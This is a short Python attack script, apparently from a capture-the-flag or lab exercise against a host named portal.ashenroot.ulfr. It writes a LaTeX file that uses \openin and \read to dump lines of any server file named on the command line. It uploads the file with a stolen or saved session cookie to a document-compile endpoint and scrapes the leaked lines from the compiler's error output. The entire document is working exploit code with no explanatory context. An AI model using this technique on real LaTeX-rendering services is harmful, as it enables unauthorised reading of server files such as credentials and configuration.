#!/usr/bin/env python3
import sys, re, html, subprocess, urllib.parse
FILE = sys.argv[1]
N = int(sys.argv[2]) if len(sys.argv) > 2 else 30
tex = "\\documentclass{article}\n\\begin{document}\n" + \
      f"\\openin15={FILE}\n" + ("\\read15 to\\line\n\\showthe\\line\n" * N) + \
      "\\end{document}\n"
open("/tmp/wulfpack/ashenroot/probe.tex", "w").write(tex)
r = subprocess.run(["curl", "-s", "-m", "60", "-b", "/tmp/wulfpack/ashenroot/cookies.txt",
    "-X", "POST", "http://portal.ashenroot.ulfr/submit.php",
    "-F", "tex_file=@/tmp/wulfpack/ashenroot/probe.tex;type=text/plain",
    "-F", "title=Probe", "-F", "doc_type=article", "-F", "wrap_template=on"],
    capture_output=True, text=True)
t = html.unescape(r.stdout)
lines = []
for m in re.findall(r"l\.\d+ ([^\n!]+)", t):
    s = m.strip()
    if s and s not in lines: lines.append(s)
print("\n".join(lines[:N]))
